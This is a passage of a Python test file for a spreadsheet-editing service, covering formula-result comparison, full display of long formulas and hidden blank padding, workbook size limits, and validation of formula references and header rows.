    ws.append(["Item", "Amt", "Calc"])
    ws.append(["a", 10, "=SUMPRODUCT(--(B2:B3>5),B2:B3)"])
    ws.append(["b", 20, "=B3*2"])
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(_save(wb))) as source, zipfile.ZipFile(out, "w") as target:
        for item in source.infolist():
            body = source.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                text = body.decode()
                for ref, value in (("C2", 30), ("C3", 40)):
                    text = re.sub(rf'(<c r="{ref}"[^>]*><f>[^<]*</f>)<v\s*/?>(</v>)?', rf"\g<1><v>{value}</v>", text)
                body = text.encode()
            target.writestr(item, body)
    return out.getvalue()


def test_the_reading_check_lists_untouched_formulas_the_reader_will_read_differently():
    original = cached_book()
    result = apply_edits(original, [SheetEdit(op="add_column", header="Twice", formula="={Amt}*2")], sheet="Data")
    assert result.formulas_before == 2 and result.formulas_after == 4
    assert any("already has 2 formulas. Their saved results are not kept" in note for note in result.notes)

    def evaluate(path):  # what the reader's engine makes of the edited copy
        return {("DATA", "C2"): 0, ("DATA", "C3"): 40, ("DATA", "D2"): 20, ("DATA", "D3"): 40}

    check = se.reading_differences(original, result.data, "Data", {c.cell for c in result.cells}, evaluate)
    assert check["compared"] == 2 and check["total"] == 1
    assert check["differences"] == [{"sheet": "Data", "cell": "C2", "formula": "=SUMPRODUCT(--(B2:B3>5),B2:B3)",
                                     "before": "30", "after": "0"}]


def test_the_reading_check_uses_the_apps_own_formula_engine():
    from app.services.document_readers import _evaluate_xlsx_formulas

    original = cached_book()
    result = apply_edits(original, [SheetEdit(op="add_column", header="Twice", formula="={Amt}*2")], sheet="Data")
    check = se.reading_differences(original, result.data, "Data", {c.cell for c in result.cells}, _evaluate_xlsx_formulas)
    assert [(d["cell"], d["before"]) for d in check["differences"]] == [("C2", "30")]
    assert check["differences"][0]["after"] != "30"


# ---------------------------------------------------------------------------
# Second review of #1328
# ---------------------------------------------------------------------------


def test_a_long_formula_is_shown_in_full_and_a_cut_is_always_marked():
    tail = "-IF(TODAY()>DATE(2027,1,1),1000,0)"
    formula = "={Personnel}+{Fringe}+{Travel}" + "+0" * 40 + tail
    result, wb = _edit(_book(), SheetEdit(op="add_column", header="Total", formula=formula))
    stored = wb["Budget"]["E2"].value
    assert stored.endswith(tail) and result.summaries[0].count(tail) == 1  # the summary holds the whole formula
    full = result.cells[1].as_dict()
    assert full["after"] == stored and "clipped" not in full
    cut = result.cells[1].as_dict(clip=60)
    assert cut["clipped"] is True and cut["after"].endswith(f"… ({len(stored) - 60:,} more characters)")


def test_blanks_that_could_hide_part_of_a_value_are_shown():
    value = "Approved by sponsor." + " " * 100 + "Wire funds to account 1234"
    result, wb = _edit(_book(), SheetEdit(op="set_cells", cells=[CellWrite(cell="A2", value=value)]))
    assert wb["Budget"]["A2"].value == value
    assert result.cells[0].as_dict()["after"] == "Approved by sponsor.[100 spaces]Wire funds to account 1234"
    padded, _wb = _edit(_book(), SheetEdit(op="add_column", header="Note", value="  ok\tthen "))
    assert "the value “[2 spaces]ok[1 blank character]then[1 space]”" in padded.summaries[0]
    assert se.visible("a b  c") == "a b  c"


def test_the_whole_workbook_cell_count_sees_prefixed_cell_elements(monkeypatch):
    from openpyxl.utils import get_column_letter

    ns = 'xmlns:x="http://schemas.openxmlformats.org/spreadsheetml/2006/main"'
    rows = "".join(f'<x:row r="{r}">' + "".join(f'<x:c r="{get_column_letter(c)}{r}"><x:v>{r}</x:v></x:c>'
                                               for c in range(1, 4)) + "</x:row>" for r in range(1, 5))
    sheet = f'<?xml version="1.0"?><x:worksheet {ns}><x:sheetData>{rows}</x:sheetData></x:worksheet>'
    data = _with_parts(_book(notes=False), {"xl/worksheets/sheet2.xml": sheet.encode()})
    monkeypatch.setattr(se, "MAX_WORKBOOK_CELLS", 20)
    # 16 cells on Budget, 12 written <x:c> by the .NET Open XML SDK.
    assert "holds 28 cells across its sheets" in str(_error(data, SheetEdit(op="add_column", header="x", value=1)))


@pytest.mark.parametrize("headers,formula,written", [
    (["Item", "Director's Fee", "Fringe"], "={Director's Fee}*2", "=B2*2"),
    (["Item", 'Size "in"', "Fringe"], '={Size "in"}*2', "=B2*2"),
    (["Item", "Director's Fee", "PI's Pay"], "={Director's Fee}+{PI's Pay}", "=B2+C2"),
    (["Item", "Director's Fee", "Fringe"], '="{Fringe}\'s: "&{Director\'s Fee}', '="{Fringe}\'s: "&B2'),
])
def test_a_header_with_an_apostrophe_or_a_quotation_mark_can_be_named_in_a_formula(headers, formula, written):
    wb = openpyxl.Workbook()
    wb.active.title = "Budget"
    wb.active.append(headers)
    wb.active.append(["a", 1, 2])
    _result, book = _edit(_save(wb), SheetEdit(op="add_column", header="T", formula=formula))
    assert book["Budget"]["D2"].value == written


@pytest.mark.parametrize("formula,said", [
    ("=SUM(2:2)", "refers to 2:2 by its address"),
    ("={Personnel}+SUM(3:3)", "refers to 3:3 by its address"),
    ("=SUM($2:3)", "refers to $2:3 by its address"),
    ("={Personnel}0", "run together"),
    ("=1{Personnel}", "run together"),
    ("={Personnel}(1)", "run together"),
])
def test_whole_rows_and_braces_run_into_other_text_are_refused_in_a_column_formula(formula, said):
    assert said in str(_error(_book(), SheetEdit(op="add_column", header="T", formula=formula)))


def test_fixed_whole_rows_and_whole_columns_are_allowed_in_a_column_formula():
    _result, wb = _edit(_book(), SheetEdit(op="add_column", header="T", formula="={Personnel}/SUM($2:$4)+SUM(B:B)"))
    assert wb["Budget"]["E3"].value == "=B3/SUM($2:$4)+SUM(B:B)"


def test_both_sheets_of_a_3d_reference_must_be_sheets_of_the_workbook():
    assert check_formula("=SUM(Budget:Notes!A1)", ["Budget", "Notes"]) == "=SUM(Budget:Notes!A1)"
    assert check_formula("=SUM(Budget:'Notes'!A1)", ["Budget", "Notes"]) == "=SUM(Budget:'Notes'!A1)"
    for formula in ("=SUM(Nope:Notes!A1)", "=SUM(Nope:'Notes'!A1)"):
        with pytest.raises(EditError, match="refers to “Nope”"):
            check_formula(formula, ["Budget", "Notes"])


def test_a_row_of_names_over_another_row_of_names_is_not_taken_for_the_header():
    wb = openpyxl.Workbook()
    for row in (["FY26 Budget", "Draft"], ["Item", "Amount"], ["a", 1], ["b", 2]):
        wb.active.append(row)
    error = _error(_save(wb), SheetEdit(op="add_column", header="T", value=1), sheet=None)
    assert "row 2 under it holds only text as well, over rows with numbers, so row 1 may be a title" in str(error)
    # An all-text table, or one the file's reading confirms, is found as before.
    text_only = openpyxl.Workbook()
    for row in (["Name", "Dept"], ["Ann", "Bio"], ["Bob", "Chem"]):
        text_only.active.append(row)
    assert apply_edits(_save(text_only), [SheetEdit(op="add_column", header="T", value=1)]).header_row == 1
    confirmed = apply_edits(_save(wb), [SheetEdit(op="add_column", header="T", value=1)],
                            expected_headers={"Sheet": ["FY26 Budget", "Draft"]})
    assert confirmed.header_row == 1


def test_the_characters_one_edit_writes_are_bounded(monkeypatch):
    monkeypatch.setattr(se, "MAX_CHARS_WRITTEN", 30)
    error = _error(_book(), SheetEdit(op="add_column", header="Note", value="x" * 12))
    assert "write more than 30 characters" in str(error)


def test_the_reading_check_writes_into_the_folder_it_is_given(tmp_path):
    original = cached_book()
    result = apply_edits(original, [SheetEdit(op="add_column", header="Twice", formula="={Amt}*2")], sheet="Data")
    seen = []

    def evaluate(path):
        seen.append(path)
        return {}

    se.reading_differences(original, result.data, "Data", set(), evaluate, folder=str(tmp_path))
    assert seen == [str(tmp_path / "edited.xlsx")]
